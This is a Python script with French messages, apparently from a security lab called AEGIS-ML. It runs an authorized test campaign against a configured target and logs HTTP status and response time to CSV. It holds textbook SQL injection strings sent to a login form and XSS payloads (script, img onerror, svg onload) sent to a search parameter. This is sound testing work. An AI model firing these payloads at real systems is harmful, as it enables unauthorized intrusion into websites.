
"""Campagne de tests Web SQLi et XSS - laboratoire AEGIS-ML."""

import csv
import time
from pathlib import Path

import requests
from config import TARGET, WEB_PORT, assert_authorized


RESULTS_FILE = Path(__file__).with_name("web_results.csv")


SQLI_CASES = [
    ("SQLI_01", "admin' OR '1'='1"),
    ("SQLI_02", "admin' OR 1=1 --"),
    ("SQLI_03", "admin' UNION SELECT 1,2,3 --"),
    ("SQLI_04", "admin'"),
]

XSS_CASES = [
    ("XSS_01", "<script>alert(1)</script>"),
    ("XSS_02", "<script>alert('AEGIS')</script>"),
    ("XSS_03", "<img src=x onerror=alert(1)>"),
    ("XSS_04", "<svg onload=alert(1)>"),
]


def save_result(writer, scenario, category, method, status, elapsed):
    writer.writerow({
        "scenario": scenario,
        "category": category,
        "method": method,
        "status_http": status,
        "temps_ms": round(elapsed * 1000, 2),
    })


def run_sqli(session, base, writer):
    print("\n========== CAMPAGNE SQLI ==========")

    for scenario, username in SQLI_CASES:
        print(f"[{scenario}] Envoi du test SQLi...")

        start = time.perf_counter()

        try:
            response = session.post(
                f"{base}/login",
                data={"username": username, "password": "test"},
                timeout=5,
            )

            elapsed = time.perf_counter() - start

            print(f"[{scenario}] HTTP {response.status_code} - {elapsed * 1000:.2f} ms")

            save_result(
                writer, scenario, "SQLi", "POST",
                response.status_code, elapsed
            )

        except requests.RequestException as exc:
            elapsed = time.perf_counter() - start
            print(f"[{scenario}] Erreur : {exc}")

            save_result(
                writer, scenario, "SQLi", "POST",
                "ERROR", elapsed
            )

        time.sleep(0.5)


def run_xss(session, base, writer):
    print("\n========== CAMPAGNE XSS ==========")

    for scenario, payload in XSS_CASES:
        print(f"[{scenario}] Envoi du test XSS...")

        start = time.perf_counter()

        try:
            response = session.get(
                f"{base}/search",
                params={"q": payload},
                timeout=5,
            )

            elapsed = time.perf_counter() - start

            print(f"[{scenario}] HTTP {response.status_code} - {elapsed * 1000:.2f} ms")

            save_result(
                writer, scenario, "XSS", "GET",
                response.status_code, elapsed
            )

        except requests.RequestException as exc:
            elapsed = time.perf_counter() - start
            print(f"[{scenario}] Erreur : {exc}")

            save_result(
                writer, scenario, "XSS", "GET",
                "ERROR", elapsed
            )

        time.sleep(0.5)


def main():
    assert_authorized(TARGET)

    base = f"http://{TARGET}:{WEB_PORT}"
    session = requests.Session()

    print("[AEGIS-ML] Début de la campagne Web")
    print(f"[AEGIS-ML] Cible autorisée : {TARGET}:{WEB_PORT}")

    with RESULTS_FILE.open("w", newline="", encoding="utf-8") as file:
        fieldnames = [
            "scenario", "category", "method",
            "status_http", "temps_ms"
        ]
        writer = csv.DictWriter(file, fieldnames=fieldnames)
        writer.writeheader()

        run_sqli(session, base, writer)
        run_xss(session, base, writer)

    print("\n[AEGIS-ML] Campagne terminée.")
    print(f"[AEGIS-ML] Résultats : {RESULTS_FILE}")


if __name__ == "__main__":
    main()
